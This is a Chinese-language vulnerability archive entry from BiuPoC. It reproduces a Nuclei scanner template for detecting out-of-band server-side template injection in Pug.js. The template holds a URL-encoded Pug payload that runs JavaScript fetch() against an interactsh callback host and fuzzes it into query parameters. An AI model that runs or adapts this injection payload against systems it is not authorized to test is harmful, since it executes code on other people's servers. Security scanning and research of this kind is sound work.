---
title: 'pugjs-oob: Pug.js - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Pug.js
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/pugjs-oob.yaml
biupoc_url: https://poc.biu.life/ti/5hkBuHtA3JYI9-mwwWtHaZ4ILDSUXPC1yx5Nk5IGbuFDDkCSVnVXgPlHxYKSLByraEaaV5nN_EzhrjKaHYLi3cyBbCKbXtVzV9c
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/pugjs-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://exploitnotes.org/exploit/web/template-engine/pug.html
- https://www.hackingloops.com/ssti-in-pug/
---

# pugjs-oob: Pug.js - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5hkBuHtA3JYI9-mwwWtHaZ4ILDSUXPC1yx5Nk5IGbuFDDkCSVnVXgPlHxYKSLByraEaaV5nN_EzhrjKaHYLi3cyBbCKbXtVzV9c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pug.js
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pugjs-oob

info:
  name: Pug.js - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://pugjs.org/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

variables:
  prefix: "{{rand_text_alpha(5)}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '%23%7Bfunction%28%29%7B%0A%20%20fetch%28%22http%3A%2F%2F{{interactsh-url}}%22%2C%20%7B%0A%20%20%20%20headers%3A%20%7B%0A%20%20%20%20%20%20%22{{prefix}}%22%3A%20%22application%2Fjson%22%0A%20%20%20%20%7D%0A%20%20%7D%29%0A%7D%28%29%7D'

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers-condition: and
    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'http')"
          - "contains(to_lower(interactsh_request), to_lower(prefix))"
        condition: and
# digest: 4a0a004730450221009f8cd05de5f7a7e35c15a48aa0c15a307895a6fea3c9ae6f1d836d5c4e05bfc30220497660d1015cad3d86dba2c1490c69371d2cf1d7dd89b67ff13185818a4129ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pugjs-oob-pug-js-out-of-band-template-injection.yaml`](../../pocs/2025/2025_pugjs-oob-pug-js-out-of-band-template-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/pugjs-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://exploitnotes.org/exploit/web/template-engine/pug.html
- https://www.hackingloops.com/ssti-in-pug/
